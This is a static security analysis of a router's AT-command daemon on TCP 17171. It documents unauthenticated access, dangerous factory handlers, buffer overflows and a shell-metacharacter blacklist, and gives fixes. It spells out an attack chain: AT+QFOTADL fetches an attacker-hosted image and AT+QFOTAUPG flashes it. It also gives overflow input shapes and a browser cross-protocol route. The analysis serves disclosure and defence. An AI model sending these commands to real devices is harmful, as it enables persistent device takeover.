# AT-command daemon: atcid on TCP 17171 and atci_service (Q-018)

Static analysis only (decompiled C, strings, a few radare2 disassembly checks of the rootfs binaries, 4 Dec 2026).
Nothing was sent to the device for this page. The live facts reused here are F-903 (no authentication, `AT`/`ATI` tested)
and F-904/F-905 (firewall, listening ports). Findings: F-1201 … F-1212 (see the end of the page).

Sources: `decompiled/all/atcid.c`, `atci_service.c`, `libql_atcmd.so.c`; binaries `rootfs/usr/bin/atcid`,
`usr/bin/atci_service`, `usr/lib/libql_atcmd.so`; init scripts `etc/init.d/atcid`, `etc/init.d/atci_service`.
Dispatch tables were dumped from the binaries (name, op mask, handler, with relocations resolved). The scratch scripts
are in the session scratchpad (`r5_at/tables.py`, `plt.py`) and are not needed to repeat the reading.

Binary hardening: `atcid` is a **non-PIE** ET_EXEC loaded at 0x400000, with stack canary, NX and full RELRO.
`libql_atcmd.so` is PIC but built **without a stack canary**. Both daemons are started by procd as **root** with
`respawn` and unlimited core size (init scripts, START=96).

## 1. Architecture [C]

```
LAN client ──TCP 0.0.0.0:17171──┐
/dev/ttyGS0, /dev/ttyGS1 (USB)──┤                 ┌─ custom table (11 cmds, in atcid) ──── local actions
/dev/ttyS2 (if quectel_main_uart)┤  atcid readline ├─ quectel table (46 cmds, libql_atcmd.so in atcid) ── local actions
/dev/adb_atci_socket (unix) ────┘  (one thread,   ├─ generic table (25 names) ──unix /dev/atci-service──> atci_service (21 handlers)
                                     select loop)  ├─ generic-sys table (6 names) ── socket never opened (inert)
                                                   └─ everything else ── socketpair ── MIPC thread ── mipc_msg TLV 0xffff8100 ── CCCI ── modem
```

- **Listener.** `main` (`FUN_004033b0`) calls `bind_network_sock(0, 0x4313)` (`FUN_00405910`): `socket(AF_INET,
  SOCK_STREAM)`, `SO_REUSEADDR`, `bind(htonl(0) = INADDR_ANY, htons(17171))`, `listen(…, 2)`. The address and port are
  hard-coded; there is no UCI option or interface name. That is why it is on 0.0.0.0. It is IPv4 only (AF_INET).
  The socket is opened in every boot mode (in META mode only the USB VCOM ports are skipped).
- **Accept.** `adb_socket_accept` (`FUN_00405444`) calls `accept()` and throws the peer address away. There is **no
  authentication, password, token, or source-address allow-list** anywhere in the path (also confirmed live, F-903).
  The firewall (F-904) is the only control.
- **Concurrency.** One thread runs the `readline` (`FUN_00407a90`) / `readerLoop` (`FUN_00408f80`) select loop over seven
  descriptors. Only **one TCP client** is served: a new connection on 17171 calls `shutdown()` + `close()` on the
  previous client (fd slot 6) and takes its place. Commands run synchronously, so a slow handler blocks the whole daemon,
  including the USB AT ports.
- **Framing.** A line ends at `\r` or `\n`. A line is used only when it starts with `AT` (any case); other lines are
  dropped silently. This means non-AT text in the same stream (for example HTTP headers) is ignored, not rejected (see §4).
- **Modem path.** For type-1 (modem) commands, `connectTarget(1)` uses a socketpair to an in-process MIPC thread
  (`connectToMPCI`). `run_at_cmd` (`FUN_0040da70`) wraps the text in a `mipc_msg` TLV (0xffff8100) and waits with
  `mipc_msg_sync_timeout`. MIPC reaches the modem over CCCI (`/sys/kernel/ccci/boot` is checked for `md1:4`). This is the
  same MIPC channel `cm` uses (F-041). **The modem command text is not filtered.** The only special cases are the SMS
  PDU/text input mode (`AT+CMGS/CMGW/CMGC/CNMA`, Ctrl-Z/ESC handling) and `ATV0/ATV1` (numeric results).

## 2. Commands handled on the AP side (not sent to the modem) [C unless marked]

`process_cmd_line` (`FUN_0040ad60`) checks the tables in this order: custom → generic → generic-sys → Quectel → modem.
Matching uses the command name cut at `=` or `?` (`cut_cmd_line`, `FUN_0040a1b0`). The op mask of each entry decides
which forms are allowed: 0x02 basic, 0x04 action (`AT+X`), 0x08 read (`AT+X?`), 0x10 test (`AT+X=?`), 0x20 set (`AT+X=…`).
A form that is not allowed returns `NOT IMPLEMENTED`.

**Shell-metacharacter filter.** Only for the Quectel table, `quectel_command_hdlr` (`FUN_0040a2bc`) rejects a line that
contains any of `` ` ; | & < > $ `` (7 characters at 0x412baa). Several handlers repeat this check through
`check_atcmd_char` (libql_atcmd `0x106150`). It does not block spaces, quotes, `(`, `)`, `*` or `\`. Newlines cannot occur
because they end the line. Within these limits **no handler builds a shell command in which an attacker can start a
second command** (likely). Argument injection (extra options to `ping`, `echo`, `cp`) is still possible.

Flags: **SH** = runs a shell command, **FS** = reads or writes files, **NV** = writes persistent identity or NV data,
**PWR** = reboot or power-off, **FW** = firmware or boot-slot change, **NET** = changes network or radio state.

### 2a. atcid custom table (0x427dc8, 11 entries, code inside atcid)
| Command | Handler | What it does | Flags |
|---|---|---|---|
| `ATQ0V1E`, `ATE0`, `ATE1` | `0x40bd30` | Echo and result-code mode | – |
| `AT+CCLK` | `0x40b360` | Reads or **sets the AP system clock** (`settimeofday`), using the UCI timezone | NET (time) |
| `AT+CSDF` | `0x40b06c` | Date-format variable | – |
| `AT+ESUO` | `0x40c030` | Sets property `persist.vendor.service.atci.sim` (the default SIM for AT) | – |
| `AT%REBOOT` | `0x40c5bc` | `system("reboot -d 3")`; the GOT slot 0x426aa0 is `system` | **PWR, SH** (fixed) |
| `AT%EURC` | `0x40bec0` | Starts or stops URC forwarding | – |
| `AT+SIM` | `0x40f6d8` | SIM slot status through MIPC | – |
| `AT+UANT` | `0x41036c` | Antenna test: sends `AT+CFUN=4` (**radio off**), `AT+ERFTX`, `AT+ERAT` to the modem | **NET** |
| `AT+GDCXO` | `0x40c678` | Reads `/proc/mt6685` | FS (read) |

### 2b. Quectel table (0x427528, 46 entries; handlers in `libql_atcmd.so`, running inside atcid as root)
| Command | Handler (libql_atcmd) | What it does | Flags |
|---|---|---|---|
| `ATI`, `AT+CGMI/GMI/CGMM/GMM/QGMR/CSUB/CVERSION/QINISTAT/QHVN/QKENDC/QGGNSSCN` | various | Identity and version strings | – |
| **`AT+QFOTADL="<url or /path>"`** | `quectel_at_download_version_handler` 0x10e99c | URL: runs `popen("/bin/ping www.baidu.com")` as a connectivity gate, then **libcurl downloads the URL to `/tmp/sysupgrade.bin`** (`download_file_func` 0x10e694). The URL is any http(s) URL (a LAN host works) and there is no allow-list. Local path: `system("cp -r <path> /tmp/")` if `<path>` is a regular file | **FW, FS, SH** |
| **`AT+QFOTAUPG`** | `quectel_at_upgrade_version_handler` 0x10f020 | Finds a `/tmp` file whose name contains `sysupgrade` and starts a thread with `system("/sbin/sysupgrade -v /tmp/<name>")` | **FW, SH, PWR** |
| `AT+QBOOTCTRL="reset"/"switch"`, `AT+QBOOTCTRL?` | 0x111714 | `/sbin/quec_bootctrl -R` (reset boot-control data) or **`-F` (force A/B rollback)**; `?` runs `-q` | **FW, SH** (fixed) |
| `AT+QPOWD=0/1` | 0x11228c | `poweroff -f` / `poweroff` in a thread (also sends a modem power-down for `1`) | **PWR, SH** (fixed) |
| `AT+QADBCTL=0/1` | 0x1126f4 | Sets UCI `usb.service_adb_enable`, then `/etc/init.d/usb.init restart` (**adbd over USB**) | SH (fixed), NET |
| `AT+QUCICFG=0..2` | 0x111264 | Sets UCI `system.@system[0].fcc_ic_type` (RF regulatory profile) | NET |
| `AT+QMNCFG=…` | 0x115054 | LAN IP, DHCP, VLAN, MPDN (APN/user/password), connect, **`"reset"` = `ifdown -a`, rebuilds `network.wan`, restarts the firewall**. LAN/DHCP/VLAN call `ql_lan_config.sh`, which is **not in the rootfs** (those fail); IP input is validated | **NET, SH** |
| `AT+QEGMR=1,5,"<sn>"` / `=0,5` | 0x109f38 | **Writes / reads the serial number in `/mnt/vendor/nvcfg/serial_number`** | **NV, FS** |
| `AT+EGMR=…` | 0x110d64 | Forwards `at+egmr=<args>` to the modem (MTK IMEI/NV write command; whether the production modem accepts writes is unknown — guess) | **NV** (modem) |
| `AT+QWSETMAC=…` | 0x119edc | Reads `/etc/wireless/l1profile.dat`; **writes a Wi-Fi MAC to `/mnt/vendor/nvcfg/<file>`** | **NV, FS** |
| `AT+QXQCN=<0/1>,<0-10>` / `?` | 0x110e40 | `system("echo %s %s > /sys/devices/platform/tx-pwr/ql_md_tx_pwr")` (TX power); see F-1206 | SH, NET |
| `AT+QPING="<host>",…` | `FUN_0010f520` | `popen("ping <host> -c … -s … -W …")`, results echoed to `/dev/ttyGS0` with `system("/bin/echo …")` | SH |
| `AT+QFTCMD="SDtest"` | 0x10f42c | `mount -o rw /dev/mmcblk1p1 /mnt/sdcard` if present | SH (fixed), FS |
| `AT+QITC=…` | 0x118104 | Runs `/bin/sh -c "<cmd>"` / `"<cmd> '<arg>'"` for commands from a module list loaded from an encrypted config. `'` is rejected in arguments. No config was found in the rootfs (`/etc/quectel` is missing), so it is probably inert — **guess** | SH |
| `AT+QSECBOOT="status"` | 0x112d2c | Reads the eFuse secure-boot state from `/sys/bus/nvmem/devices/mtk-devinfo0/nvmem` (read-only) | FS (read) |
| `AT+QAGPIO`, `AT+QCLKCHIPSW`, `AT+QPLPBK`, `AT+QETH`, `AT+QPCIE`, `AT+QTEST`, `AT+QADC`, `AT+QTEMP`, `AT+QSLICTEST`, `AT+QFTEST`, `AT+QUSBBOOT`, `AT+QBOOTMODE`, `AT+QSCLK`, `AT+QPRTPARA`, `AT+QDRDISETIDX`, `AT+QITC` | various | Factory tests: Isink/GPIO via `system(sprintf(fmt,int))`, clock buffer on/off, PCIe/PHY loopback, `swconfig … get link`, `lspci`, ADC/temperature reads, NAND stress or erase-count reads, partition parameters | SH (fixed or integer), FS |
| `AT+E5GOPT`, `AT+ESBP`, `AT+ERAT` | various | Thin wrappers that pass the text on to the modem | NET |
| `AT+TEST` | 0x10fde8 | Test command | – |

### 2c. Generic table → atci_service (`generic_command_hdlr` `FUN_004023d4`, table 0x41f008, 21 handlers)
atcid lists 25 names (0x427144). atci_service implements 21 of them; the others (`AT+CBC`, `AT%CCT`, `AT+CBKLT`,
`AT%LEDON`) get no handler.
| Command | Handler | What it does | Flags |
|---|---|---|---|
| `AT%POWEROFF[=n\|f\|delay]` | `FUN_00405e68` | `system("/sbin/poweroff -d %d" / "-f" / "-n")` | **PWR, SH** (integer) |
| `AT%RESTART`, `AT%SAFERESTART` | 0x406024, 0x406114 (Ghidra missed the bodies) | "Ready to restarting system after %d seconds", reboot from a thread (strings `RESTARTING SYSTEM`, `svc power reboot`; `svc` does not exist on this rootfs) — likely | **PWR** |
| `AT%FBOOT` | `FUN_00405db4` | Reads a counter from `/data/system/called_pre_boots.dat` | FS (read) |
| `AT+TGPIO=<n>,<op>` | `FUN_00403a64` | **Sets or reads any GPIO** through `/sys/devices/platform/10004000.pinctrl/mt_gpio` (fork/exec of `echo`/`cat`/`grep`/`awk`, integer arguments) | NET/hardware |
| `AT%SGMII`, `AT%RGMII` | 0x4084d0, 0x4088ec | SGMII register dump and toggle through `/dev/mem`; `ifconfig eth0/eth1 up` (fixed addresses) — likely | hardware |
| `AT%EHUID` | `FUN_00409b0c` | Reads `/data/huid` | FS (read) |
| `AT%NAND`, `AT%EMMC`, `AT%MEMCARD`, `AT+USBTYPEC`, `AT%PCIE`, `AT+BTS`, `AT+KEY`, `AT%SLEEP`, `AT%LEDTEST`, `AT%LCDTEST`, `AT%GPS/GNSS/CWGPS` | various | Factory tests: sizes, thermal zones, key and LED tests, GPS through `/data/server` | FS (read), LED |

The generic-sys table (`AT%DIAL`, `%MUTE`, `%CONFERENCE`, `%SUPPLEMENTARYSERVICE`, `%FLIGHT`, `%IMSENABLE`) is sent to
fd `0x426e38`. `connectTarget` never opens that fd (only targets 1 and 3 are handled), so these commands are inert — likely.

**Answer to Q-018:** there is no free-form shell command. The filtering is a 7-character blacklist on the Quectel
table only. Modem commands are not filtered. The AP-side handlers include reboot, power-off, A/B-slot rollback,
**download-and-sysupgrade of arbitrary firmware**, writes to the serial number and Wi-Fi MAC in NV, ADB enable, GPIO
control and network reset.

## 3. Memory safety of the request path

| # | Where | Issue | Confidence |
|---|---|---|---|
| a | `readline` `FUN_00407a90` | `read(fd, buf, 0x1800)` into 0x1808-byte buffers. Line assembly stops at 0x1800. `memcpy` to the command buffer at struct +0x1fc (0x1804 bytes) uses that length. The SMS-text merge checks `len1+len2+4 < 0x1802`. **No overflow found.** Small issue: on Ctrl-Z/ESC with an empty buffer, a 2-byte write lands 1 byte before the buffer, inside the same struct (harmless). | confirmed (no bug) / guess (1-byte) |
| b | `readDataFromTarget*` `0x40714c/0x40765c/0x4099e8` | `recv(…, 0x1800)` into 0x1801–0x1808 buffers; responses from internal sockets, not the TCP client | confirmed safe |
| c | **`quectel_at_qxqcn_hdlr` libql_atcmd `0x110e40`** | `snprintf(sp+0x50, 0x7f, "echo %s %s > /sys/…ql_md_tx_pwr", tok1, tok2)` in a **0x90-byte frame** (`stp x29,x30,[sp,-0x90]!`). Only 0x40 bytes remain, so up to **0x3f bytes are written past the frame** into the caller's frame record (saved x29/x30 of `quectel_command_hdlr`) and its saved registers. `tok1` only has to make `atoi() ≤ 1` (for example `0` followed by about 60 characters); `tok2` must be 0–10. No canary in libql_atcmd. The caller's canary sits at the top of its 0x840-byte frame and is not reached. When `quectel_command_hdlr` returns, the corrupted LR is loaded. atcid is non-PIE (0x40xxxx) and the original upper bytes of LR are zero, so a partial overwrite without NUL bytes is plausible. Reachable without authentication from the LAN. | **overflow confirmed** (disassembly); LR control **likely**; code execution **guess** (not attempted) |
| d | `gain_sub_string` 0x10e4b8 / `gain_point_string` 0x10e5a0 | `memcpy` of the quoted / comma-separated parameter into fixed `.bss` buffers (about 100 bytes at 0x135c96 / 0x135cfa) **with no length limit** (up to about 6 KB). Overflows the following globals (the 0x96-byte command buffers at 0x135d5e, 0x135df4) and goes past the end of `.bss` (0x135f58). Used by QFOTADL, QPING, QFTCMD and the PHY loopback | likely (crash); exploitation guess |
| e | `ql_send_at_cmd_to_md` 0x107690 | `strncpy(out, modem_resp, strlen(modem_resp))` into the 0x800-byte response buffer, with no limit. Needs a modem response longer than 2 KB to one of the wrapped commands | guess |
| f | `strrpc` 0x10705c | `strcat` into a 128-byte stack buffer with no limit; callers not traced | guess |
| g | `run_at_cmd` `FUN_0040da70` | Length is truncated to 16 bits for `malloc`, but the input is limited to 0x1800 | confirmed safe |

## 4. Impact for a LAN attacker and recommended fix

Reachable from: any host on the LAN or main Wi-Fi. Not reachable from guest Wi-Fi or WAN (F-904, F-903).
**Possibly reachable from a web page** that a LAN user opens: a cross-protocol HTTP POST to `http://<router>:17171/` whose
body contains `AT…\r\n` lines. atcid silently ignores the HTTP header lines (none start with `AT`), and port 17171 is not
on browsers' blocked-port lists. Current browsers' private/local-network-access protections may block or prompt for
this, depending on browser and version. **Guess, not tested.**

Worst realistic outcome (likely, not tested live):
1. **Persistent compromise without authentication:** `AT+QFOTADL="http://<lan-host>/x"` then `AT+QFOTAUPG` downloads an
   attacker image and runs `/sbin/sysupgrade` on it as root. Page 06 shows that sysupgrade itself accepts a gzip tar
   containing `vendor_info`. The Zyxel signature check is in `zcmd`, and this path skips `zcmd` (F-6xx, page 06). The only
   preconditions are that `www.baidu.com` answers ping (internet access) and that the device can fetch the URL. Whether
   secure boot or dm-verity (F-005) catches a modified rootfs at the next boot is the remaining unknown (page 01).
2. Without flashing: full modem control (F-903: bands, attach, APN, SMS sending at the subscriber's cost, reading
   IMSI/ICCID/IMEI), **NV writes** (serial number, Wi-Fi MAC, possibly IMEI through `AT+EGMR`), **A/B rollback**, ADB
   enable, GPIO toggling, AP clock change, network reset (`AT+QMNCFG="reset"`), reboot and power-off loops (DoS).
3. Memory corruption (F-1206) gives a second route to code execution inside atcid as root. At minimum, atcid crashes
   and procd restarts it.

Recommended fix (vendor):
- Do not open the TCP listener in production builds, or bind it to 127.0.0.1. Open it only in factory/META mode, and
  require authentication (a per-unit secret) if it must exist.
- Remove factory handlers from production (QFOTADL/QFOTAUPG, QBOOTCTRL, QPOWD, QADBCTL, QMNCFG, QEGMR, QWSETMAC, EGMR
  passthrough, AT%REBOOT/POWEROFF/RESTART, TGPIO, SGMII). Use an allow-list for modem passthrough.
- Fix `quectel_at_qxqcn_hdlr` (use `sizeof` of the real buffer) and bound `gain_sub_string`/`gain_point_string`. Build
  libql_atcmd with `-fstack-protector-strong`; build atcid as PIE.
- Use `execv` instead of `system()`/`popen()`; verify firmware signatures inside sysupgrade, not only in zcmd. Run atcid
  without root.
- Add a defence-in-depth firewall rule that drops 17171 on every interface except loopback.

Owner mitigation (only if agreed; record it in BASELINE with its undo first): an iptables rule that allows 17171 only
from 127.0.0.1, or stopping atcid (`/etc/init.d/atcid stop`). `cm` talks to the modem through its own MIPC client
(F-041), so it probably does not need atcid — guess.

## 5. Safe read-only checks for the owner (no state change)

Over SSH on the device:
- `grep ql_atcmd /proc/$(pidof atcid)/maps` — libql_atcmd is loaded inside atcid (§2b).
- `grep -E 'Uid|PPid' /proc/$(pidof atcid)/status; grep Uid /proc/$(pidof atci_service)/status` — both run as root.
- `netstat -tlnp | grep 17171` (IPv4 only, 0.0.0.0) and `ls -l /dev/atci-service /dev/adb_atci_socket`.
- `ls -l /tmp/sysupgrade* /mnt/vendor/nvcfg/ /etc/quectel 2>&1` — no leftover images; NV files exist; ITC config missing.

Over TCP 17171, **only test (`=?`) and read (`?`) forms**, which per the tables do not change anything:
- `AT+QXQCN=?` → expected `+QXQCN: (0,1),(0-10)` (proves the AP-side Quectel table is reachable over TCP).
- `AT+QFOTADL=?` and `AT+QFOTAUPG=?` → expected `NOT IMPLEMENTED` (the handlers exist; only that form is refused).
- `AT+QBOOTCTRL=?` → `("reset","switch")`. `AT+QADBCTL?` → current ADB flag.
- Optional: `AT+QSECBOOT="status"` reads the eFuse secure-boot state (read-only per code, likely). This answers a page-01
  question.

Do **not** send set or action forms of anything in §2 (and no `AT+CFUN`, `AT+EGMR=1,…`, `AT+QFOTA*`).

## Findings
- **F-1201** — atcid binds TCP 17171 with hard-coded INADDR_ANY (no config), IPv4 only, opened in every boot mode; accept discards the peer address; no auth or allow-list. — confirmed — `FUN_004033b0`, `FUN_00405910`, `FUN_00405444`.
- **F-1202** — Single-threaded select loop, one TCP client at a time (a new connection kicks the old one); modem commands go unfiltered through an in-process MIPC socketpair → `mipc_msg` → CCCI. — confirmed — `FUN_00407a90`, `FUN_00408f80`, `FUN_0040da70`.
- **F-1203** — 82 command names are handled on the AP side (11 custom, 46 Quectel in libql_atcmd as root, 25 generic → atci_service with 21 handlers); the only filter is a 7-char shell-metachar blacklist on the Quectel table. No free-form shell command; injection into the fixed shell templates is blocked. — confirmed (tables) / likely (no injection).
- **F-1204** — `AT+QFOTADL="<url>"` + `AT+QFOTAUPG` download an arbitrary URL to `/tmp/sysupgrade.bin` and run `/sbin/sysupgrade -v` on it as root, without authentication → persistent firmware replacement from the LAN. — likely (code confirmed; acceptance per page 06; not tested).
- **F-1205** — Other unauthenticated state changes: A/B rollback (`AT+QBOOTCTRL`), power-off/reboot (`AT+QPOWD`, `AT%REBOOT`, `AT%POWEROFF`, `AT%RESTART`), serial-number and Wi-Fi-MAC NV writes (`AT+QEGMR`, `AT+QWSETMAC`), ADB enable (`AT+QADBCTL`), GPIO set (`AT+TGPIO`), AP clock (`AT+CCLK`), radio off (`AT+UANT`), network reset (`AT+QMNCFG="reset"`), regulatory profile (`AT+QUCICFG`). — confirmed (static).
- **F-1206** — Stack overflow in `quectel_at_qxqcn_hdlr` (libql_atcmd 0x110e40): `snprintf` size 0x7f into 64 bytes at sp+0x50 of a 0x90 frame, no canary, overwrites the caller's saved x29/x30; atcid is non-PIE. — overflow confirmed, LR control likely, RCE guess.
- **F-1207** — Unbounded `memcpy` of quoted/comma parameters into ~100-byte `.bss` buffers (`gain_sub_string` 0x10e4b8, `gain_point_string` 0x10e5a0). — likely.
- **F-1208** — `ql_send_at_cmd_to_md` copies modem responses into a 2 KB buffer without a limit; `strrpc` uses `strcat` into a 128-byte buffer. — guess.
- **F-1209** — The TCP line parser itself is bounded (0x1800) and found safe. — confirmed.
- **F-1210** — `AT+EGMR` is passed through to the modem (MTK IMEI/NV write syntax); whether the production modem accepts writes is unknown. — guess.
- **F-1211** — Cross-protocol reachability from a browser (HTTP body lines starting with `AT` are executed, headers ignored). — guess (untested; depends on browser local-network protections).
- **F-1212** — `AT+QITC` runs config-defined `/bin/sh -c` commands, but no module config is present in the rootfs; the generic-sys commands have no target socket. — likely inert.
